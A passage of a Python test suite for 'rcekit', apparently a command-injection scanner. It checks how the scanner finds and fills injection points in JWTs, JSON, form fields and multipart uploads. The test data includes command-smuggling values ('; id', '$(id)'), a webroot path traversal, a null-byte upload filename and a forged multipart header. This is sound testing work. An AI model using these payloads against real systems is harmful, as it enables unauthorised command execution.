        spec = self._spec(_b64(json.dumps({"role": "guest"})), tokens=("absent",))
        with self.assertRaises(ValueError):
            spec.render("x")

    # -- enumeration --------------------------------------------------------

    def _capture(self):
        inner = json.dumps({"user": "ali", "role": "guest"})
        jwt = _b64u('{"alg":"HS256"}') + "." + _b64u(inner) + ".c2ln"
        raw = ("POST /s?state=" + _b64(inner) + " HTTP/1.1\r\n"
               "Host: target.example\r\n"
               "Cookie: tok=" + jwt + "\r\n"
               "Content-Type: application/json\r\n\r\n"
               '{"blob": "' + _b64(inner) + '"}')
        return raw, parse_raw_request(raw)

    def test_fields_inside_each_carrier_become_points(self):
        _raw, req = self._capture()
        blobs = {p.name for p in rcekit.enumerate_injection_points(req) if p.kind == "blob"}
        self.assertEqual(blobs, {"state>user", "state>role", "tok>user", "tok>role",
                                 "blob>user", "blob>role"})

    def test_the_carrier_keeps_its_own_point(self):
        # A sink may read the token before decoding it, so the opaque value is
        # still worth probing. These are additions, not replacements.
        _raw, req = self._capture()
        kinds = {(p.kind, p.name) for p in rcekit.enumerate_injection_points(req)}
        self.assertIn(("query", "state"), kinds)
        self.assertIn(("cookie", "tok"), kinds)
        self.assertIn(("json", "blob"), kinds)

    def test_the_label_names_the_codec_and_the_carrier(self):
        _raw, req = self._capture()
        labels = {p.label for p in rcekit.enumerate_injection_points(req)
                  if p.kind == "blob" and p.name.endswith("role")}
        self.assertIn("b64 blob in query param 'state', field 'role'", labels)
        self.assertIn("jwt blob in cookie 'tok', field 'role'", labels)

    def test_the_kind_can_be_narrowed_away(self):
        _raw, req = self._capture()
        narrowed = rcekit.enumerate_injection_points(req, kinds=("query", "cookie", "json"))
        self.assertFalse([p for p in narrowed if p.kind == "blob"])

    def test_the_point_count_per_blob_is_bounded(self):
        # The bound is enforced inside the leaf walk, which `blob_points` hands
        # the limit to. A slice afterwards would be dead code -- mutation
        # testing showed removing one changed nothing, because the walk cannot
        # return more leaves than it was asked for -- so this asserts the
        # bound through the path that actually carries it.
        wide = json.dumps({"k%d" % i: str(i) for i in range(400)})
        carrier = rcekit.InjectionPoint("query", "t", "query param 't'", (0,))
        self.assertEqual(len(rcekit.blob_points(carrier, _b64(wide))),
                         rcekit._BLOB_POINT_LIMIT)
        self.assertEqual(len(rcekit.blob_points(carrier, _b64(wide), limit=5)), 5)

    # -- placement and the location it names --------------------------------

    def test_placement_replaces_the_whole_carrier_value(self):
        _raw, req = self._capture()
        point = next(p for p in rcekit.enumerate_injection_points(req)
                     if p.kind == "blob" and p.name == "state>role")
        target, _h, _b = rcekit.place_injection_point(
            req["target"], req["headers"], req["body"], point, "FUZZ")
        self.assertIn("state=FUZZ", target)

    def test_each_carrier_names_the_slot_its_value_is_rendered_in(self):
        _raw, req = self._capture()
        slots = {}
        for point in rcekit.enumerate_injection_points(req):
            if point.kind != "blob" or not point.name.endswith("role"):
                continue
            slots[point.outer.kind] = next(iter(rcekit.point_locations(point)))
        self.assertEqual(slots, {"query": "url", "cookie": "header", "json": "body"})

    def test_a_blob_still_goes_through_its_carriers_own_encoding(self):
        # The subtlety, and a bug while writing this: re-wrapping replaces the
        # inner encoding, never the carrier's. Raw base64 in a query string
        # carries `+`, which a form parser reads as a space.
        #
        # The payload is `~~~` because that is a value whose *base64 output*
        # contains a `+` -- found by search, since the character appears only
        # for particular byte triples. A payload merely containing `+` proves
        # nothing here: that `+` is inside the document being encoded, so
        # base64 consumes it and the output may carry none. An earlier version
        # of this test asserted on such a payload and passed while measuring
        # nothing, which is the second fixture in this file to do that.
        spec = self._spec(_b64(json.dumps({"role": "guest"})))
        raw = spec.render("~~~")
        self.assertIn("+", raw, "fixture must produce a + in the base64 output")
        rendered = rcekit.BlobLocation(spec, "query_value", "blob[b64]")("~~~")
        self.assertNotIn("+", rendered, "a query value must be percent-encoded")
        self.assertIn("%2B", rendered)
        # The JSON-leaf carrier escapes for JSON instead, so the `+` stays.
        as_json = rcekit.BlobLocation(spec, "json_string", "blob[b64]")("~~~")
        self.assertIn("+", as_json)
        self.assertNotIn("%", as_json)

    def test_the_location_prints_readably_for_the_run_log(self):
        # The resolved location is logged with `%s`; a bare lambda would print
        # its address.
        spec = self._spec(_b64(json.dumps({"role": "guest"})))
        self.assertEqual("%s" % rcekit.BlobLocation(spec, "raw", "blob[b64]"), "blob[b64]")

    def test_the_encoder_accepts_a_callable_without_disturbing_the_names(self):
        kit = RCEKit()
        self.assertEqual(kit._encode_for_location("a b", "raw"), "a b")
        self.assertEqual(kit._encode_for_location("x", lambda p: "wrapped:" + p), "wrapped:x")
        with self.assertRaises(ValueError):
            kit._encode_for_location("x", "no_such_location")
        # A blob location is never operator-supplied, so the CLI's choices are
        # untouched by any of this.
        self.assertNotIn("blob", RCEKit.body_location_choices())


class BlobAuthSchemeTestCase(unittest.TestCase):
    """`Authorization: Bearer <token>` was advertised and never reached.

    The patterns anchor on the encoded form alone, so the header value as read
    matched none of them and the bearer case produced no points at all while
    the reference doc named it. The scheme is split off before decoding and put
    back when the value is rebuilt -- stripping it without restoring it would
    send a header the target cannot parse."""

    def _header_capture(self, value):
        raw = ("GET /s HTTP/1.1\r\nHost: target.example\r\n"
               "Authorization: " + value + "\r\n\r\n")
        return parse_raw_request(raw)

    def _claims(self):
        return json.dumps({"user": "ali", "role": "guest"})

    def _jwt(self):
        return _b64u('{"alg":"HS256"}') + "." + _b64u(self._claims()) + ".c2ln"

    def test_a_bearer_token_is_reached(self):
        req = self._header_capture("Bearer " + self._jwt())
        names = [p.name for p in rcekit.enumerate_injection_points(req, thorough=True)
                 if p.kind == "blob"]
        self.assertEqual(names, ["Authorization>user", "Authorization>role"])

    def test_the_scheme_comes_back_or_the_header_is_invalid(self):
        req = self._header_capture("Bearer " + self._jwt())
        point = next(p for p in rcekit.enumerate_injection_points(req, thorough=True)
                     if p.kind == "blob" and p.name.endswith("role"))
        rebuilt = point.blob.render("; id")
        self.assertTrue(rebuilt.startswith("Bearer "), rebuilt)
        token = rebuilt.split(" ", 1)[1].split(".")[1]
        payload = token + "=" * (-len(token) % 4)
        self.assertEqual(
            json.loads(base64.urlsafe_b64decode(payload).decode())["role"], "; id")

    def test_a_token_with_no_scheme_still_works_and_records_none(self):
        # The near neighbour: a cookie or a bare header carries no scheme, and
        # restoring one that was never there would corrupt the value.
        req = self._header_capture(self._jwt())
        point = next(p for p in rcekit.enumerate_injection_points(req, thorough=True)
                     if p.kind == "blob" and p.name.endswith("role"))
        self.assertEqual(point.blob.scheme, "")
        self.assertFalse(point.blob.render("x").startswith(" "))

    def test_a_scheme_whose_token_is_not_a_blob_yields_nothing(self):
        # `Basic dXNlcjpwYXNz` decodes to `user:pass`, which is not JSON, so it
        # is refused for the reason every non-blob value is.
        for value in ("Basic " + _b64("username:password-long-enough"),
                      "Bearer not-a-blob-at-all", "Negotiate " + _b64("plain text here")):
            req = self._header_capture(value)
            self.assertFalse(
                [p for p in rcekit.enumerate_injection_points(req, thorough=True)
                 if p.kind == "blob"], value)


class BlobRefusalBaselineTestCase(unittest.TestCase):
    """A rewritten signed blob refuses the control as well as the probes.

    The payload-free control carries the canary *inside* the blob, so it carries
    a rewritten one -- and a rewritten JWT no longer matches its signature. A
    target that verifies refuses the control exactly as it refuses every probe,
    `payload_refused` requires the control to have got through, and a run that
    reached no sink at all reported `negative` about every probe. That is the
    one outcome this tool exists to refuse, and the documentation claimed
    `blocked`.

    A second baseline puts the captured value back verbatim and lends only its
    *status*. The evidence differential still rests on the canary control's
    channels, which is the comparison that has to hold the payload constant."""

    def _claims(self):
        return json.dumps({"user": "ali", "role": "guest"})

    def _jwt(self):
        return _b64u('{"alg":"HS256"}') + "." + _b64u(self._claims()) + ".c2ln"

    def _run(self, route, param_value, kinds=("blob",)):
        gen = RCEKit()
        with local_target(route) as base:
            host = base.split("//", 1)[1]
            capture = ("GET /s?tok=" + param_value + " HTTP/1.1\r\n"
                       "Host: " + host + "\r\n\r\n")
            req = parse_raw_request(capture)
            point = next(p for p in rcekit.enumerate_injection_points(req, kinds=kinds)
                         if p.kind == kinds[0])
            url, method, data, headers, _l = rcekit.build_request_inputs(
                capture, point=point, scheme="http")
            overrides = rcekit.point_locations(point)
            records = list(gen.generate_payload_records(
                selected_contexts=["raw"], selected_environments=["unix"],
                mode="detection"))
            return gen.run_detection(
                iter(records), url=url, methods=["reflected"], method=method,
                data=data, headers=headers, timeout=5.0, max_payloads=3,
                url_location=overrides.get("url") or "query_value",
                body_location=overrides.get("body"),
                config={"probe_depth": "quick"},
                header_location=overrides.get("header") or "header")

    def test_a_verifying_target_reports_blocked_not_a_clean_negative(self):
        token = self._jwt()

        def route(method, path, params, headers, body):
            # Anything but the captured token is a signature mismatch.
            if params.get("tok") == token:
                return 200, "welcome"
            return 401, "invalid signature"

        results = self._run(route, token)
        self.assertTrue(results)
        self.assertEqual({r["verdict"] for r in results}, {"blocked"})

    def test_a_target_that_does_not_verify_is_unaffected(self):
        # The near neighbour: with nothing rejecting the rewrite, the baseline
        # changes no verdict and the run reads as it did before.
        token = self._jwt()

        def route(method, path, params, headers, body):
            return 200, "ok"

        results = self._run(route, token)
        self.assertTrue(results)
        self.assertEqual({r["verdict"] for r in results}, {"negative"})

    def test_the_baseline_is_fired_only_for_a_blob_point(self):
        # One extra pre-probe request for a blob point and none for an ordinary
        # one, so an unrelated run does not pay for this.
        token = self._jwt()
        counts = {"n": 0}

        def route(method, path, params, headers, body):
            counts["n"] += 1
            return 200, "ok"

        counts["n"] = 0
        self._run(route, token, kinds=("blob",))
        with_blob = counts["n"]
        counts["n"] = 0
        self._run(route, token, kinds=("query",))
        plain = counts["n"]
        self.assertEqual(with_blob - plain, 1,
                         "a blob point costs exactly one baseline request more")

    def test_the_baseline_lends_its_status_and_not_its_body(self):
        # The evidence differential must stay on the canary control. A target
        # that echoes whatever it receives would otherwise have the captured
        # blob standing in for a payload-free response.
        token = self._jwt()
        seen = []

        def route(method, path, params, headers, body):
            value = params.get("tok", "")
            seen.append(value)
            return 200, "echo " + value

        results = self._run(route, token)
        self.assertTrue(any(v == token for v in seen),
                        "the baseline must send the captured value verbatim")

        # The canary is *inside* the blob, so it is base64 on the wire and no
        # literal search finds it. An earlier version of this test looked for
        # the string and failed for that reason -- the third fixture in this
        # file to assert on content an encoding had already consumed.
        def claims_of(value):
            segments = value.split(".")
            if len(segments) != 3:
                return {}
            payload = segments[1] + "=" * (-len(segments[1]) % 4)
            try:
                return json.loads(base64.urlsafe_b64decode(payload).decode())
            except Exception:
                return {}

        carried = [claims_of(v) for v in seen]
        self.assertTrue(
            any(any(str(field).startswith("rcekit-control-") for field in claim.values())
                for claim in carried),
            "the canary control must still go through the blob for the differential")
        # And it goes through the blob rather than replacing it, so the control
        # differs from a probe in the field under test and in nothing else.
        self.assertTrue(any(set(claim) == {"user", "role"} for claim in carried if claim),
                        "the control keeps the document's shape")
        self.assertEqual({r["verdict"] for r in results}, {"negative"})


class JsonScalarLeafTestCase(unittest.TestCase):
    """A boolean and a `null` are places the application reads input too.

    An empty JSON string and an empty form value were candidates already, so
    these were the last scalars excluded -- and the exclusion came from the
    *response* walk, where it is right for a reason that does not hold here:
    `true` can carry no computed value, so searching a response for one is a
    wasted comparison, while `{"debug": true}` reaching a shell is as ordinary
    as `{"host": "x"}` doing it.

    The payload goes in as a JSON string, which is the only form that leaves
    the body parseable, so the leaf's type changes. That is a real limit and the
    test below records it rather than hiding it."""

    def _names(self, body):
        return [p.name for p in rcekit.enumerate_injection_points(_json_capture(body))
                if p.kind == "json"]

    def _place(self, body, name, mark="FUZZ"):
        req = _json_capture(body)
        point = next(p for p in rcekit.enumerate_injection_points(req)
                     if p.kind == "json" and p.name == name)
        return rcekit.place_injection_point(
            req["target"], req["headers"], req["body"], point, mark)[2]

    def test_booleans_and_nulls_are_candidates(self):
        self.assertEqual(
            self._names('{"host": "x", "debug": true, "opt": null, "n": 3}'),
            ["host", "debug", "opt", "n"])

    def test_a_nested_and_an_array_scalar_are_reached(self):
        self.assertEqual(self._names('{"a": {"b": false}, "c": [null, true]}'),
                         ["a.b", "c[0]", "c[1]"])

    def test_placement_keeps_the_body_parseable_and_changes_the_type(self):
        # Both halves asserted, because the type change is the documented cost
        # of being able to test the field at all.
        placed = self._place('{"host": "x", "debug": true}', "debug")
        self.assertEqual(json.loads(placed), {"host": "x", "debug": "FUZZ"})
        self.assertIsInstance(json.loads(placed)["debug"], str)

    def test_a_null_leaf_is_replaced_not_removed(self):
        placed = self._place('{"opt": null, "keep": null}', "opt")
        self.assertEqual(json.loads(placed), {"opt": "FUZZ", "keep": None})

    def test_the_response_walk_still_skips_them(self):
        # The near neighbour, and the point of the whole change: the two walks
        # ask opposite questions, so widening the request side must not widen
        # the response side. A boolean channel would be a wasted comparison.
        gen = RCEKit()
        self.assertEqual(gen._json_leaf_channels('{"f": true, "g": null}'), [])
        self.assertEqual(gen._json_leaf_channels('{"s": "v", "n": 2}'),
                         [("JSON field s", "v"), ("JSON field n", "2")])

    def test_a_container_is_still_not_a_candidate(self):
        # Objects and arrays carry no value of their own; replacing one would
        # test the shape rather than a field.
        self.assertEqual(self._names('{"o": {}, "a": [], "s": "x"}'), ["s"])


class RepeatedUrlencodedKeyTestCase(unittest.TestCase):
    """`a=1&a=2` is ordinary, and only the first was ever testable.

    A checkbox array and a repeated filter both post one name several times.
    Addressing by name alone rewrote the first occurrence for every candidate,
    so the later ones were counted as covered and probed nowhere -- the same
    bug a repeated multipart field had, and it is fixed the same way, by making
    the position the authority and keeping the name as the key that placement
    re-checks."""

    QUERY = "GET /s?a=1&a=2&b=3 HTTP/1.1\r\nHost: target.example\r\n\r\n"

    def _query_points(self):
        return [p for p in rcekit.enumerate_injection_points(parse_raw_request(self.QUERY))
                if p.kind == "query"]

    def _place_query(self, point, mark="FUZZ"):
        req = parse_raw_request(self.QUERY)
        return rcekit.place_injection_point(
            req["target"], req["headers"], req.get("body", ""), point, mark)[0]

    def test_each_occurrence_is_its_own_point(self):
        points = self._query_points()
        self.assertEqual([(p.name, p.tokens) for p in points],
                         [("a", (0,)), ("a", (1,)), ("b", (2,))])

    def test_each_occurrence_is_placed_at_its_own_position(self):
        first, second, other = self._query_points()
        self.assertEqual(self._place_query(first), "/s?a=FUZZ&a=2&b=3")
        self.assertEqual(self._place_query(second), "/s?a=1&a=FUZZ&b=3")
        self.assertEqual(self._place_query(other), "/s?a=1&a=2&b=FUZZ")

    def test_the_index_is_shown_only_where_it_distinguishes_something(self):
        # The near neighbour: `b` appears once, so the index would be noise.
        labels = [p.label for p in self._query_points()]
        self.assertEqual(labels, ["query param 'a' (#1)", "query param 'a' (#2)",
                                  "query param 'b'"])

    def test_a_form_body_gets_the_same_treatment(self):
        req = _urlencoded_capture("tag=a&tag=b&x=1")
        points = [p for p in rcekit.enumerate_injection_points(req) if p.kind == "form"]
        self.assertEqual([(p.name, p.tokens) for p in points],
                         [("tag", (0,)), ("tag", (1,)), ("x", (2,))])
        placed = [rcekit.place_injection_point(req["target"], req["headers"],
                                               req["body"], p, "FUZZ")[2] for p in points]
        self.assertEqual(placed, ["tag=FUZZ&tag=b&x=1", "tag=a&tag=FUZZ&x=1",
                                  "tag=a&tag=b&x=FUZZ"])

    def test_a_point_whose_position_no_longer_names_that_key_places_nothing(self):
        # An index without the name it was enumerated under means the request
        # moved underneath the point; rewriting whatever sits there now would
        # attribute a finding to the wrong parameter.
        req = parse_raw_request(self.QUERY)
        point = rcekit.InjectionPoint("query", "a", "x", (2,))
        self.assertIsNone(rcekit.place_injection_point(
            req["target"], req["headers"], req.get("body", ""), point, "FUZZ"))

    def test_naming_a_parameter_rewrites_every_occurrence(self):
        # `-p NAME` goes through _place_param_marker, which addresses by name
        # and has no index to give. Without an index this helper rewrites
        # EVERY matching pair, which is what it did before the index existed.
        #
        # Pinned against the measured prior behaviour, not against what the
        # change made convenient: an earlier version of this test asserted
        # `a=FUZZ&a=2&b=3` because the implementation had started doing that,
        # and review caught it. Keeping only the first is a false negative
        # wearing a tidy diff -- an application that reads the last value of a
        # repeated key never sees the payload, and the run says `negative`
        # about a sink it never reached.
        self.assertEqual(rcekit._mark_urlencoded_param("a=1&a=2&b=3", "a", "FUZZ"),
                         "a=FUZZ&a=FUZZ&b=3")
        self.assertEqual(rcekit._mark_urlencoded_param("cmd=one&cmd=two", "cmd", "FUZZ"),
                         "cmd=FUZZ&cmd=FUZZ")
        self.assertIsNone(rcekit._mark_urlencoded_param("a=1", "zz", "FUZZ"))

    def test_the_two_callers_ask_different_questions(self):
        # The distinction the index exists for, asserted side by side so the
        # two cannot drift into each other: enumeration asks which of these
        # positions is the sink, `-p NAME` asks for the name wherever it goes.
        blob = "cmd=one&cmd=two"
        self.assertEqual(rcekit._mark_urlencoded_param(blob, "cmd", "FUZZ", 1),
                         "cmd=one&cmd=FUZZ")
        self.assertEqual(rcekit._mark_urlencoded_param(blob, "cmd", "FUZZ"),
                         "cmd=FUZZ&cmd=FUZZ")

    def test_naming_a_parameter_end_to_end_is_unchanged_from_before(self):
        # The regression as the operator would meet it, through the whole
        # `-p NAME` path rather than the helper alone.
        raw = "GET /s?cmd=one&cmd=two HTTP/1.1\r\nHost: t.example\r\n\r\n"
        url, _m, _d, _h, _inj = rcekit.build_request_inputs(raw, param="cmd")
        self.assertEqual(url, "http://t.example/s?cmd=FUZZ&cmd=FUZZ")

    def test_a_byte_order_mark_on_the_first_key_still_resolves(self):
        # The 3.1.2 behaviour, re-checked because this change rewrote the loop
        # that carries it: the point is named without the mark and the body
        # keeps its own bytes.
        body = rcekit._BOM + "cmd=a&cmd=b"
        req = _urlencoded_capture(body)
        points = [p for p in rcekit.enumerate_injection_points(req) if p.kind == "form"]
        self.assertEqual([(p.name, p.tokens) for p in points], [("cmd", (0,)), ("cmd", (1,))])
        placed = rcekit.place_injection_point(req["target"], req["headers"],
                                              req["body"], points[1], "FUZZ")[2]
        self.assertEqual(placed, rcekit._BOM + "cmd=a&cmd=FUZZ")


class MultipartInjectionPointTestCase(unittest.TestCase):
    """A multipart body has fields, and until now none of them were tested.

    The form branch split the body on `&` and produced one point named after a
    Content-Disposition line. Every probe for it rewrote a part *header*, so it
    could not confirm anything, while `user`, `avatar` and `note` -- the fields
    the form actually posts -- were never reached. The run still printed a
    point and a probe count, which is the failure that matters: coverage
    reported and not delivered reads exactly like a clean target.
    """

    def setUp(self):
        self.req = parse_raw_request(RAW_MULTIPART)

    def _points(self, **kwargs):
        return rcekit.enumerate_injection_points(self.req, **kwargs)

    def _place(self, name, mark="FUZZ"):
        point = next(p for p in self._points()
                     if p.kind == "multipart" and p.name == name)
        return rcekit.place_injection_point(
            self.req["target"], self.req["headers"], self.req["body"], point, mark)

    def test_every_part_is_a_point_including_the_file_part(self):
        self.assertEqual([p.name for p in self._points() if p.kind == "multipart"],
                         ["user", "avatar", "note"])

    def test_the_form_branch_no_longer_makes_a_point_out_of_a_part_header(self):
        # The counterexample, not just the fix: a point whose name is a
        # Content-Disposition line is the bug's signature.
        names = [p.name for p in self._points()]
        self.assertFalse([p for p in self._points() if p.kind == "form"])
        self.assertFalse([n for n in names if "Content-Disposition" in n],
                         f"a part header is still being offered as a field: {names}")

    def _read_back(self, body):
        """Parse the rendered body with the standard library's MIME parser.

        Not with rcekit's own splitter: a parser and a renderer that are wrong
        in the same direction agree with each other, and the question here is
        whether the application on the other end can read what we send."""
        import email
        ctype = next(v for n, v in self.req["headers"] if n.lower() == "content-type")
        msg = email.message_from_string(f"Content-Type: {ctype}\r\n\r\n{body}")
        self.assertTrue(msg.is_multipart(), "the rendered body is not valid multipart")
        return {part.get_param("name", header="content-disposition"):
                part.get_payload(decode=True).decode("utf-8")
                for part in msg.get_payload()}

    def test_a_part_value_is_replaced_and_the_others_are_left_alone(self):
        _, _, body = self._place("note")
        self.assertEqual(self._read_back(body),
                         {"user": "alice", "avatar": "line one\nline two",
                          "note": "FUZZ"})

    def test_the_part_keeps_its_own_headers(self):
        # The file part is still a file part; we are testing its value, not
        # rewriting what the application thinks it received.
        _, _, body = self._place("avatar")
        self.assertIn('filename="a.txt"', body)
        self.assertIn("Content-Type: text/plain", body)

    def test_the_rendered_body_uses_crlf_and_keeps_content_untouched(self):
        """The line endings a capture loses, and the one it must not invent.

        `parse_raw_request` normalises the whole request to LF, so a multipart
        body read back from a file no longer has the endings it was sent with
        and RFC 2046 wants CRLF between the delimiters and part headers. The
        newline *inside* an uploaded text file is content, and stays."""
        _, _, body = self._place("note")
        self.assertNotIn("\n------WebKitFormBoundaryAbC123",
                         body.replace("\r\n", "\x00"),
                         "a delimiter is preceded by a bare newline")
        self.assertIn("line one\nline two", body)
        self.assertTrue(body.endswith("------WebKitFormBoundaryAbC123--\r\n"))

    def test_a_field_that_is_not_there_places_nothing(self):
        point = rcekit.InjectionPoint("multipart", "absent", "multipart field 'absent'")
        self.assertIsNone(rcekit.place_injection_point(
            self.req["target"], self.req["headers"], self.req["body"], point, "FUZZ"))

    def test_a_probe_and_its_control_differ_only_in_the_field_under_test(self):
        """Both go through the same renderer, so the control holds everything
        else constant -- which is the whole basis on which `executed` rests."""
        _, _, probed = self._place("note", "PAYLOAD")
        _, _, control = self._place("note", "CONTROL")
        self.assertEqual(probed.replace("PAYLOAD", "X"), control.replace("CONTROL", "X"))

    def test_the_kind_can_be_narrowed_like_any_other(self):
        self.assertEqual({p.kind for p in self._points(kinds=("multipart",))},
                         {"multipart"})

    def test_a_body_that_does_not_parse_yields_no_points_rather_than_garbage(self):
        req = parse_raw_request(
            RAW_MULTIPART.split("\r\n\r\n")[0] + "\r\n\r\nnot a multipart body at all")
        self.assertFalse([p for p in rcekit.enumerate_injection_points(req)
                          if p.kind in {"multipart", "form"}])


RAW_MULTIPART_REPEATED = (
    "POST /upload HTTP/1.1\r\n"
    "Host: target.example\r\n"
    "Content-Type: multipart/form-data; boundary=----Bnd\r\n"
    "\r\n"
    "------Bnd\r\n"
    'Content-Disposition: form-data; name="files[]"; filename="a.txt"\r\n'
    "\r\n"
    "AAA\r\n"
    "------Bnd\r\n"
    'Content-Disposition: form-data; name="files[]"; filename="b.txt"\r\n'
    "\r\n"
    "BBB\r\n"
    "------Bnd\r\n"
    'Content-Disposition: form-data; name="files[]"; filename="c.txt"\r\n'
    "\r\n"
    "CCC\r\n"
    "------Bnd\r\n"
    'Content-Disposition: form-data; name="note"\r\n'
    "\r\n"
    "hello\r\n"
    "------Bnd--\r\n"
)


class RepeatedMultipartFieldTestCase(unittest.TestCase):
    """Several parts may post under one name, and each is its own value.

    A multi-file input and a checkbox array both do it. Addressing a part by
    name alone rewrote the *first* one for every candidate, so a form posting
    three files produced three points, probed the first file three times, and
    never touched the other two -- while the run reported three points of
    coverage. That is the same failure this whole change was written to remove,
    one level further in: a probe count that does not mean what it says.

    So the part index is the authority, as `tokens` already is for a JSON leaf.
    """

    def setUp(self):
        self.req = parse_raw_request(RAW_MULTIPART_REPEATED)
        self.points = [p for p in rcekit.enumerate_injection_points(self.req)
                       if p.kind == "multipart"]

    def _values(self, body):
        """The part contents of a rendered body, read back positionally."""
        return [seg.split("\r\n\r\n", 1)[1].rstrip("\r\n")
                for seg in body.split("------Bnd")[1:-1]]

    def test_each_repeated_part_is_its_own_point(self):
        self.assertEqual([p.name for p in self.points],
                         ["files[]", "files[]", "files[]", "note"])
        self.assertEqual([p.tokens for p in self.points],
                         [(0,), (1,), (2,), (3,)])

    def test_each_point_rewrites_its_own_part(self):
        """The counterexample. Before the index, every one of these was `AAA`."""
        placed = []
        for index, point in enumerate(self.points):
            _t, _h, body = rcekit.place_injection_point(
                self.req["target"], self.req["headers"], self.req["body"],
                point, f"MARK{index}")
            placed.append(self._values(body))
        self.assertEqual(placed, [
            ["MARK0", "BBB", "CCC", "hello"],
            ["AAA", "MARK1", "CCC", "hello"],
            ["AAA", "BBB", "MARK2", "hello"],
            ["AAA", "BBB", "CCC", "MARK3"],
        ])

    def test_a_repeated_name_says_which_part_a_finding_came_from(self):
        labels = [p.label for p in self.points]
        self.assertEqual(labels[:3], ["multipart field 'files[]' (part 1)",
                                      "multipart field 'files[]' (part 2)",
                                      "multipart field 'files[]' (part 3)"])
        self.assertEqual(len(set(labels)), len(labels), "two points read alike")

    def test_a_name_posted_once_keeps_the_plain_label(self):
        # The index is not noise in the common case.
        self.assertEqual(self.points[3].label, "multipart field 'note'")

    def test_a_point_that_no_longer_describes_the_body_places_nothing(self):
        # An index without the name it was enumerated under means the body
        # moved underneath the point; rewriting whatever sits there now would
        # attribute a finding to the wrong field.
        point = rcekit.InjectionPoint("multipart", "files[]", "x", (3,))
        self.assertIsNone(rcekit.place_injection_point(
            self.req["target"], self.req["headers"], self.req["body"],
            point, "FUZZ"))


RAW_UPLOAD = (
    "POST /upload HTTP/1.1\r\n"
    "Host: target.example\r\n"
    "Content-Type: multipart/form-data; boundary=----B1\r\n"
    "\r\n"
    "------B1\r\n"
    'Content-Disposition: form-data; name="user"\r\n'
    "\r\n"
    "alice\r\n"
    "------B1\r\n"
    'Content-Disposition: form-data; name="avatar"; filename="a.txt"\r\n'
    "Content-Type: text/plain\r\n"
    "\r\n"
    "line one\r\n"
    "------B1\r\n"
    # Parameter order is free in RFC 7578 and libraries differ, so the
    # filename-first spelling is an ordinary capture rather than a curiosity.
    'Content-Disposition: form-data; filename="second.png"; name="report"\r\n'
    "\r\n"
    "PNGDATA\r\n"
    "------B1--\r\n"
)


class MultipartFilenameInjectionPointTestCase(unittest.TestCase):
    """An upload's filename is a value the application reads, and it had no point.

    Only part *content* was replaceable: `place_injection_point` rebuilt each
    part as `[head, content]` and preserved the header verbatim, so
    `filename="a.txt"` was unreachable. A filename is where a traversal, a
    double extension or a name a converter shells out with has to go, and those
    are the routes from an upload to execution.

    This kind is the inverse of `multipart`: the part header changes and the
    content is left alone."""

    def setUp(self):
        self.req = parse_raw_request(RAW_UPLOAD)
        self.points = rcekit.enumerate_injection_points(self.req)

    def _place(self, index, mark="FUZZ"):
        point = next(p for p in self.points
                     if p.kind == "filename" and p.tokens == (index,))
        return rcekit.place_injection_point(
            self.req["target"], self.req["headers"], self.req["body"], point, mark)[2]

    def test_only_parts_declaring_a_filename_are_candidates(self):
        # The plain `user` field is not an upload and has no filename to probe.
        self.assertEqual([(p.name, p.tokens) for p in self.points if p.kind == "filename"],
                         [("avatar", (1,)), ("report", (2,))])

    def test_a_filename_point_is_labelled_by_the_field_that_carries_it(self):
        labels = [p.label for p in self.points if p.kind == "filename"]
        self.assertEqual(labels, ["multipart filename of 'avatar'",
                                  "multipart filename of 'report'"])

    def test_content_points_still_come_first(self):
        kinds = [p.kind for p in self.points]
        self.assertLess(kinds.index("multipart"), kinds.index("filename"),
                        "a part's content is the higher-yield half of it")

    def test_placement_rewrites_the_header_and_leaves_the_content(self):
        body = self._place(1)
        self.assertIn('name="avatar"; filename="FUZZ"', body)
        self.assertIn("line one", body, "the upload's content is untouched")
        # Every other part survives byte for byte.
        self.assertIn('name="user"', body)
        self.assertIn('filename="second.png"; name="report"', body)

    def test_placement_handles_the_filename_first_spelling(self):
        body = self._place(2)
        self.assertIn('filename="FUZZ"; name="report"', body)
        self.assertIn("PNGDATA", body)
        self.assertIn('filename="a.txt"', body, "the other upload is untouched")

    def test_a_point_that_no_longer_describes_the_body_places_nothing(self):
        point = rcekit.InjectionPoint("filename", "avatar", "x", (2,))
        self.assertIsNone(rcekit.place_injection_point(
            self.req["target"], self.req["headers"], self.req["body"], point, "FUZZ"))

    def test_a_part_with_no_filename_places_nothing(self):
        point = rcekit.InjectionPoint("filename", "user", "x", (0,))
        self.assertIsNone(rcekit.place_injection_point(
            self.req["target"], self.req["headers"], self.req["body"], point, "FUZZ"))

    def test_the_kind_can_be_narrowed(self):
        only = rcekit.enumerate_injection_points(self.req, kinds=("filename",))
        self.assertEqual({p.kind for p in only}, {"filename"})
        without = rcekit.enumerate_injection_points(self.req, kinds=("multipart",))
        self.assertFalse([p for p in without if p.kind == "filename"])

    def test_the_point_names_its_own_encoder(self):
        # A filename sits in a part header, so its escaping is a property of
        # the position rather than of the body -- the same reason an XML point
        # names one.
        point = next(p for p in self.points if p.kind == "filename")
        self.assertEqual(rcekit.point_body_location(point), "multipart_filename")
        content = next(p for p in self.points if p.kind == "multipart")
        self.assertIsNone(rcekit.point_body_location(content))


class MultipartFilenameEncodingTestCase(unittest.TestCase):
    """Three characters cannot reach a part header as themselves.

    The quote and the backslash are syntax: RFC 7578's quoted-string form needs
    them escaped, or the name is truncated at the payload's own quote. CR and LF
    are a safety matter and not a syntactic one -- a newline in a part header
    does not corrupt the request, it *forges a new part*, which is a different
    vulnerability and one no notice afterwards can undo."""

    def setUp(self):
        self.kit = RCEKit()

    def _encode(self, payload):
        return self.kit._encode_for_location(payload, "multipart_filename")

    def test_the_payloads_this_kind_exists_for_pass_through_untouched(self):
        # A traversal and a double extension are the point of the kind, and
        # neither contains a character the header reserves.
        for payload in ("../../../webroot/x.jsp", "x.jsp.", "shell.php%00.png",
                        "; id", "$(id)", "a|b&&c"):
            self.assertEqual(self._encode(payload), payload)

    def test_a_quote_is_escaped_rather_than_dropped(self):
        # The Windows `for /f "delims="` probe carries quotes, so dropping such
        # probes would cost the cmd.exe dialect this whole carrier.
        self.assertEqual(self._encode('a"b'), 'a\\"b')
        self.assertIn('\\"delims=\\"', self._encode('for /f "delims=" %i in (1) do x'))

    def test_the_backslash_is_escaped_before_the_quote(self):
        # Order matters: escaping the quote first would then escape the escape
        # it just added.
        self.assertEqual(self._encode("a\\b"), "a\\\\b")
        self.assertEqual(self._encode('a\\"b'), 'a\\\\\\"b')

    def test_a_newline_cannot_forge_a_part(self):
        forged = 'x.txt\r\n\r\n------B1\r\nContent-Disposition: form-data; name="evil"'
